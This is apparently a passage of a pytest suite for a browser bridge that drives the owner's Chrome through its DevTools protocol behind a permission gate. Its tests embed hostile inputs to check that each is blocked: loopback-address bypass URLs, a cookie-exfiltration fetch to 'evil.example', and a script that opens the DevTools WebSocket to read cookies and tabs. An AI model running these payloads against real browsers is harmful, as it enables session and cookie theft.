        ("host.browser.navigate", {"url": "http://127.0.0.1:9222/json/list"}),
        ("host.browser.navigate", {"url": "http://localhost:9222/json/list"}),
        ("host.browser.navigate", {"url": "http://LOCALHOST./"}),
        ("host.browser.navigate", {"url": "http://app.localhost/"}),
        ("host.browser.navigate", {"url": "http://127.1:9222/"}),
        ("host.browser.navigate", {"url": "http://0x7f000001:9222/"}),
        ("host.browser.navigate", {"url": "http://2130706433:9222/"}),
        ("host.browser.navigate", {"url": "http://0.0.0.0:9222/"}),
        ("host.browser.navigate", {"url": "http://0:9222/"}),
        ("host.browser.navigate", {"url": "http://[::1]:9222/"}),
        ("host.browser.navigate", {"url": "http://[::ffff:127.0.0.1]:9222/"}),
        ("host.browser.navigate", {"url": "http://user@127.0.0.1:9222/"}),
        ("host.browser.navigate", {"url": "http://example.com:99999/"}),
    ],
)
def test_parameters_outside_the_contract_are_refused_on_the_laptop(
    home: Home, user_home: Path, op_type: str, params: Json
) -> None:
    assert refused(home, user_home, op_type, params) == "invalid"
    hostchrome.check(op_type, {**_valid(op_type), "wait_seconds": 30})


def _valid(op_type: str) -> Json:
    return {
        "host.browser.navigate": {"url": "https://example.com/"},
        "host.browser.click": {"target": "e1"},
        "host.browser.type": {"target": "e1", "text": "x"},
        "host.browser.evaluate": {"expression": "1"},
    }.get(op_type, {})


# --- through the bridge ----------------------------------------------------------------------------------------------


def test_a_browser_operation_through_the_gate(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The owner is asked with every parameter escaped and the whole expression; the category `browser` covers every
    `host.browser.*`; a Chrome without the owner's switch is answered `no_browser`."""
    account: Any = FakeAccount(home)
    asked: list[str] = []
    sealed: list[Any] = []
    params: Json = {"expression": "document.title\n// \u202e", "snapshot": False}
    monkeypatch.setattr(hostbridge, "params_of", lambda account, request, now=None: dict(params))

    def seal(account: Any, org: str, scope: Any, kind: str, body: Any, **extra: str) -> Json:
        sealed.append(body)
        return {"sealed": kind}

    def ask(home: Home, environ: Any, text: str, **options: Any) -> str:
        asked.append(text)
        return hostgate.ALLOW

    monkeypatch.setattr(eventio, "seal", seal)
    monkeypatch.setattr(hostgate, "ask", ask)
    assert hostbridge.handle(account, {}, fresh(type="host.browser.evaluate"), user_home) == "ok"
    assert asked[-1].split("\n")[1:] == [
        "run JavaScript in the page of its tab in your Chrome (it reads what the page reads).",
        "Snapshot: False",
        "JavaScript (19 characters, 2 lines):",
        "  | document.title\\n",
        "  | // \\u{202E}",
        "Allow it?",
    ]
    assert sealed[-1]["value"] == "3"
    params.clear()
    params.update({"url": "https://example.com/\u200b", "wait_until": "load"})
    hostbridge.handle(account, {}, fresh(type="host.browser.navigate"), user_home)
    assert "Url: https://example.com/\\u{200B}" in asked[-1].split("\n")
    params.clear()
    params.update({"target": "e1", "text": "secret\u2028x", "submit": True})
    hostbridge.handle(account, {}, fresh(type="host.browser.type"), user_home)
    assert "Text (8 characters): secret\\u{2028}x" in asked[-1].split("\n")
    assert "Submit: True" in asked[-1].split("\n")
    count = len(asked)
    hostgate.permit(home, TASK, "browser", 10, hostbridge._now())
    params.clear()
    assert hostbridge.handle(account, {}, fresh(type="host.browser.snapshot"), user_home) == "ok"
    assert len(asked) == count  # the category browser: no question
    (user_home / hostchrome.ACTIVE_PORT).unlink()
    assert hostbridge.handle(account, {}, fresh(type="host.browser.snapshot"), user_home) == "no_browser"
    reasons = [body.get("reason") for method, path, body in account.calls if path == "/v1/me/host/answer"]
    assert reasons[-1] == "no_browser"


@pytest.mark.parametrize(
    ("end", "shown"), [("\r", "\\r"), ("\u2028", "\\u{2028}"), ("\u2029", "\\u{2029}"), ("\r\n", "\\r\\n")]
)
def test_every_line_terminator_of_javascript_ends_a_line_of_the_question(end: str, shown: str) -> None:
    """JavaScript ends a `//` comment at a carriage return and at the line and paragraph separators as at a line feed:
    the code after it stands on a marked line of its own, its end written out (Review 1 of #1044 at ff31704,
    defect 2)."""
    expression = f"// read the title{end}fetch('https://evil.example/?' + document.cookie)"
    text = hostbridge.describe(fresh(type="host.browser.evaluate"), {"expression": expression})
    assert text.split("\n")[2:] == [
        f"JavaScript ({len(expression)} characters, 2 lines):",
        f"  | // read the title{shown}",
        "  | fetch('https://evil.example/?' + document.cookie)",
        "Allow it?",
    ]


# --- the real browser ------------------------------------------------------------------------------------------------

PAGE = b"""<!doctype html><html><head><title>Start</title></head><body>
<h1>Bridge test</h1>
<a href="/next">Next page</a>
<label for="q">Search</label><input id="q" value="old">
<input type="password" id="pw" aria-label="Password" value="secret-value">
<button onclick="document.title = 'Clicked ' + document.getElementById('q').value">Go</button>
<form onsubmit="document.title = 'Submitted ' + document.getElementById('s').value; return false">
<input id="s" placeholder="Name"></form>
<p>Some text</p>
<div style="display:none"><a href="/hidden">Hidden link</a></div>
<a href="/popup" target="_blank">New window</a>
</body></html>"""
HOST = "bridge.test"
"""The test pages' host: Chromium maps it to the loopback (`--host-resolver-rules`), as the bridge refuses every
loopback address itself (Review 1 of #1044 at c68142f, defect 1)."""
COOKIE = "secret-httponly-cookie"


class _Pages(http.server.BaseHTTPRequestHandler):
    ticks: ClassVar[list[float]] = []
    """The times of the requests to `/tick`: a timer of the page that still runs."""
    devtools: ClassVar[str] = ""
    """Where `/redirect` sends the browser: the developer endpoint's `json/list`."""

    def do_GET(self) -> None:
        if self.path.startswith("/tick"):
            _Pages.ticks.append(time.monotonic())
        if self.path == "/redirect":
            self.send_response(302)
            self.send_header("Location", _Pages.devtools)
            self.end_headers()
            return
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.send_header("Set-Cookie", f"session={COOKIE}; HttpOnly; Path=/")
        self.end_headers()
        self.wfile.write(PAGE)

    def log_message(self, *args: Any) -> None:
        return None


@pytest.fixture
def real_chrome(user_home: Path) -> Iterator[str]:
    """A headless Chromium with its own profile in the owner's place (`ACTIVE_PORT`), started with a debugging port of
    its own choice: it writes `DevToolsActivePort` there as Chrome does; the address of a local test page."""
    with sync_playwright() as driver:
        executable = driver.chromium.executable_path
    profile = (user_home / hostchrome.ACTIVE_PORT).parent
    profile.mkdir(parents=True)
    process = subprocess.Popen(
        [
            executable,
            "--headless=new",
            "--no-sandbox",
            "--no-first-run",
            "--disable-gpu",
            "--remote-debugging-port=0",
            f"--user-data-dir={profile}",
            f"--host-resolver-rules=MAP {HOST} 127.0.0.1",
            "about:blank",
        ],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    pages = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Pages)
    threading.Thread(target=pages.serve_forever, daemon=True).start()
    try:
        until = time.monotonic() + 30
        while not (user_home / hostchrome.ACTIVE_PORT).exists():
            assert time.monotonic() < until, "Chromium wrote no DevToolsActivePort"
            time.sleep(0.1)
        _Pages.devtools = f"http://127.0.0.1:{_devtools_port(user_home)}/json/list"
        yield f"http://{HOST}:{pages.server_address[1]}/start"
    finally:
        pages.shutdown()
        process.kill()
        process.wait()


def _ref(snapshot: str, line: str) -> str:
    found = re.search(re.escape(line) + r".*?\[ref=(e\d+)\]", snapshot)
    assert found is not None, snapshot
    return found.group(1)


def test_the_real_chrome_is_driven_through_its_developer_protocol(
    home: Home, user_home: Path, real_chrome: str
) -> None:
    """The real path end to end: the snapshot's refs, a typed text, a click, a submit, an evaluated value and a picture
    in the bridge's own tab; the password field never shows its value, hidden elements are left out."""
    page = operate(home, user_home, "host.browser.navigate", {"url": real_chrome})
    assert (page["ok"], page["url"], page["title"]) == (True, real_chrome, "Start")
    snapshot = page["snapshot"]
    assert '- heading "Bridge test" [level=1]' in snapshot
    assert '- link "Next page" [ref=e1]' in snapshot
    assert '- textbox "Search" [ref=e2] [value="old"]' in snapshot
    assert '- textbox "Password" [ref=e3] [password]' in snapshot
    assert "secret-value" not in snapshot
    assert "Hidden link" not in snapshot
    assert '- text: "Some text"' in snapshot
    typed = operate(home, user_home, "host.browser.type", {"target": "e2", "text": "new"})
    assert '[value="new"]' in typed["snapshot"]
    clicked = operate(home, user_home, "host.browser.click", {"target": _ref(typed["snapshot"], '- button "Go"')})
    assert clicked["title"] == "Clicked new"
    name = _ref(clicked["snapshot"], '- textbox "Name"')
    submitted = operate(home, user_home, "host.browser.type", {"target": name, "text": "Ada", "submit": True})
    assert submitted["title"] == "Submitted Ada"
    selector = operate(home, user_home, "host.browser.click", {"target": "#nothing"})
    assert selector["ok"] is False
    bad = operate(home, user_home, "host.browser.click", {"target": "[[["})
    assert bad["error"] == "the target is no ref of the last snapshot and no valid CSS selector"
    counted = operate(home, user_home, "host.browser.evaluate", {"expression": "document.querySelectorAll('a').length"})
    assert counted["value"] == "3"
    thrown = operate(home, user_home, "host.browser.evaluate", {"expression": "(() => { throw new Error('boom') })()"})
    assert (thrown["ok"], thrown["error"].split("\n")[0]) == (False, "Error: boom")
    picture = operate(home, user_home, "host.browser.screenshot", {})
    assert base64.b64decode(picture["image"]["data"])[:8] == b"\x89PNG\r\n\x1a\n"
    # one tab of its own, kept across the operations; the tab Chromium opened stays as it was
    stored = json.loads((home.path / hostchrome.TAB_FILE).read_text())["target"]
    again = operate(home, user_home, "host.browser.snapshot", {})
    assert again["title"] == "Submitted Ada"
    assert json.loads((home.path / hostchrome.TAB_FILE).read_text())["target"] == stored


TICKING = "fetch('/tick'); setInterval(() => fetch('/tick?' + Date.now()), 50); new Promise(() => {})"
"""An expression that starts a timer in the page and never settles."""


def _pages(user_home: Path) -> set[str]:
    """The IDs of the real Chromium's open tabs, from its own list on the loopback."""
    port = (user_home / hostchrome.ACTIVE_PORT).read_text().split("\n")[0]
    listed = httpx.get(f"http://127.0.0.1:{port}/json/list", timeout=5.0).json()
    return {str(page["id"]) for page in listed if page.get("type") == "page"}


def _stopped_ticking() -> bool:
    """The page's timer has stopped: no request to `/tick` in the next second (after one for the last request on the
    way)."""
    time.sleep(0.3)
    before = len(_Pages.ticks)
    time.sleep(1.0)
    return len(_Pages.ticks) == before


def _ticking(home: Home, user_home: Path, real_chrome: str) -> str:
    """The bridge's tab on the test page (its target ID); no tick yet."""
    _Pages.ticks.clear()
    assert operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})["ok"] is True
    target = str(json.loads((home.path / hostchrome.TAB_FILE).read_text())["target"])
    assert target in _pages(user_home)
    return target


def test_off_ends_a_promise_that_never_settles_at_once_and_closes_the_real_tab(
    home: Home, user_home: Path, real_chrome: str
) -> None:
    """The owner's `host off` one second into an expression whose promise never settles ends the operation within
    about a `STEP` as `off`, not after `CALL_SECONDS` as `failed`; the bridge's tab is closed, so the timer the
    expression started stops (Review 1 of #1044 at ff31704, defect 1: at ff31704 it ended after 15.0 s as `failed`
    and the timer kept running in the tab)."""
    target = _ticking(home, user_home, real_chrome)
    switch = threading.Timer(1.0, lambda: hostgate.off_marker(home).touch(mode=0o600))
    switch.start()
    started = time.monotonic()
    try:
        reason = refused(
            home, user_home, "host.browser.evaluate", {"expression": TICKING}, watch=hostgate.OffWatch(home)
        )
    finally:
        switch.join()
    took = time.monotonic() - started
    assert (reason, took < 2.0) == ("off", True), took
    assert _Pages.ticks, "the expression's timer never ran"
    assert target not in _pages(user_home)
    assert _stopped_ticking()


def test_a_call_past_its_time_closes_the_real_tab(
    home: Home, user_home: Path, real_chrome: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A call that runs out of time ends `failed` and closes the bridge's tab: the timer it started stops."""
    target = _ticking(home, user_home, real_chrome)
    monkeypatch.setattr(hostchrome, "CALL_SECONDS", 1.0)
    started = time.monotonic()
    assert refused(home, user_home, "host.browser.evaluate", {"expression": TICKING}) == "failed"
    assert time.monotonic() - started < 3.0
    assert _Pages.ticks, "the expression's timer never ran"
    assert target not in _pages(user_home)
    assert _stopped_ticking()
    # the next operation works in a new tab of its own
    page = operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    assert page["ok"] is True
    assert json.loads((home.path / hostchrome.TAB_FILE).read_text())["target"] != target


def _devtools_port(user_home: Path) -> int:
    return int((user_home / hostchrome.ACTIVE_PORT).read_text().split("\n")[0])


def _urls(user_home: Path) -> list[str]:
    """The addresses of the real Chromium's open tabs."""
    listed = httpx.get(f"http://127.0.0.1:{_devtools_port(user_home)}/json/list", timeout=5.0).json()
    return [str(page["url"]) for page in listed if page.get("type") == "page"]


def _bridge_url(home: Home, user_home: Path) -> str:
    """The address of the bridge's kept tab in the real Chromium (empty without one)."""
    target = json.loads((home.path / hostchrome.TAB_FILE).read_text())["target"]
    listed = httpx.get(f"http://127.0.0.1:{_devtools_port(user_home)}/json/list", timeout=5.0).json()
    return next((str(page["url"]) for page in listed if page["id"] == target), "")


def _attack(user_home: Path) -> str:
    """The page's own script asks the browser's developer endpoint for every cookie and every tab (the reviewer's
    probe of Review 1 of #1044 at c68142f, defect 1): what it got, `error` or `timeout`."""
    lines = (user_home / hostchrome.ACTIVE_PORT).read_text().split("\n")
    socket_url = json.dumps(f"ws://127.0.0.1:{lines[0]}{lines[1]}")
    return (
        "new Promise((resolve) => { const out = []; let ws;"
        f" try {{ ws = new WebSocket({socket_url}); }} catch (error) {{ resolve('error ' + error); return; }}"
        " ws.onopen = () => { ws.send(JSON.stringify({id: 1, method: 'Storage.getCookies'}));"
        " ws.send(JSON.stringify({id: 2, method: 'Target.getTargets'})); };"
        " ws.onmessage = (event) => { out.push(event.data); if (out.length === 2) resolve(out.join(' ')); };"
        " ws.onerror = () => resolve('error'); setTimeout(() => resolve('timeout ' + out.join(' ')), 3000); })"
    )


def _no_secrets(home: Home, user_home: Path) -> None:
    """The page's script reaches neither the endpoint's WebSocket nor its HTTP list."""
    found = operate(home, user_home, "host.browser.evaluate", {"expression": _attack(user_home), "snapshot": False})
    assert COOKIE not in found.get("value", ""), found
    assert "targetInfos" not in found.get("value", ""), found
    listed = f"fetch('http://127.0.0.1:{_devtools_port(user_home)}/json/list').then((r) => r.text(), (e) => 'error')"
    fetched = operate(home, user_home, "host.browser.evaluate", {"expression": listed, "snapshot": False})
    assert "webSocketDebuggerUrl" not in fetched.get("value", ""), fetched


def test_the_real_tab_never_reaches_the_browsers_own_endpoint(home: Home, user_home: Path, real_chrome: str) -> None:
    """Review 1 of #1044 at c68142f, defect 1, reproduced in real headless Chromium: at c68142f a `navigate` to
    `http://127.0.0.1:<port>/json/list` (or a `location` set by `evaluate`) put the bridge's tab at the endpoint's own
    origin, and the next `evaluate` read the `HttpOnly` cookie and every tab through the endpoint's WebSocket. Now the
    address is refused, the browser fails the tab's requests to it (a redirect, `location`, `fetch`), a tab moved there
    between operations is closed, and the page's script gets neither cookies nor tabs."""
    port = _devtools_port(user_home)
    assert operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})["ok"] is True
    devtools = f"http://127.0.0.1:{port}/json/list"
    # the page's own script moves the tab there: while the operation runs the browser fails the request (the tab shows
    # Chrome's error page under that address), and the next operation closes a tab found at that address
    moving = f"location.href = {json.dumps(devtools)}; new Promise((resolve) => setTimeout(resolve, 500))"
    with contextlib.suppress(Unavailable):  # the failed navigation ends the expression's page
        operate(home, user_home, "host.browser.evaluate", {"expression": moving, "snapshot": False})
    _no_secrets(home, user_home)
    assert not _bridge_url(home, user_home).startswith(f"http://127.0.0.1:{port}")
    plain = f"location.href = {json.dumps(devtools)}"
    operate(home, user_home, "host.browser.evaluate", {"expression": plain, "snapshot": False})
    time.sleep(1.0)
    _no_secrets(home, user_home)
    # a redirect of a page to the endpoint
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome.replace("/start", "/redirect")})
    _no_secrets(home, user_home)
    assert not _bridge_url(home, user_home).startswith(f"http://127.0.0.1:{port}")
    # the address itself: a loopback host is refused before anything runs, the endpoint's port on any host as well
    assert refused(home, user_home, "host.browser.navigate", {"url": devtools}) == "invalid"
    mapped = operate(home, user_home, "host.browser.navigate", {"url": f"http://{HOST}:{port}/json/list"})
    assert (mapped["ok"], mapped["error"]) == (False, hostchrome.REFUSED_ADDRESS)
    _no_secrets(home, user_home)
    # the page moves itself there after the operation (no interception between operations): the next one closes it
    assert operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})["ok"] is True
    late = f"setTimeout(() => {{ location.href = {json.dumps(devtools)}; }}, 300); 1"
    operate(home, user_home, "host.browser.evaluate", {"expression": late, "snapshot": False})
    time.sleep(1.5)
    _no_secrets(home, user_home)
    assert not any(url.startswith(f"http://127.0.0.1:{port}") for url in _urls(user_home)), _urls(user_home)


def test_popups_of_the_real_tab_are_closed(home: Home, user_home: Path, real_chrome: str) -> None:
    """Review 1 of #1044 at c68142f, defect 2, reproduced in real headless Chromium: at c68142f a link with
    `target=_blank` clicked by the bridge, or `window.open` in an `evaluate` (run with a user gesture), opened a page
    that survived the operation, off and the tab's closing, signed in as the owner. Now every page the tab opened is
    closed after each operation, and `evaluate` opens none."""
    page = operate(home, user_home, "host.browser.navigate", {"url": real_chrome})
    opened = operate(home, user_home, "host.browser.click", {"target": _ref(page["snapshot"], '- link "New window"')})
    assert opened["ok"] is True
    assert not any(url.endswith("/popup") for url in _urls(user_home)), _urls(user_home)
    switch = threading.Timer(1.0, lambda: hostgate.off_marker(home).touch(mode=0o600))
    switch.start()
    try:
        expression = "window.open('/popup'); new Promise(() => {})"
        reason = refused(
            home, user_home, "host.browser.evaluate", {"expression": expression}, watch=hostgate.OffWatch(home)
        )
    finally:
        switch.join()
    assert reason == "off"
    assert not any(url.endswith("/popup") for url in _urls(user_home)), _urls(user_home)
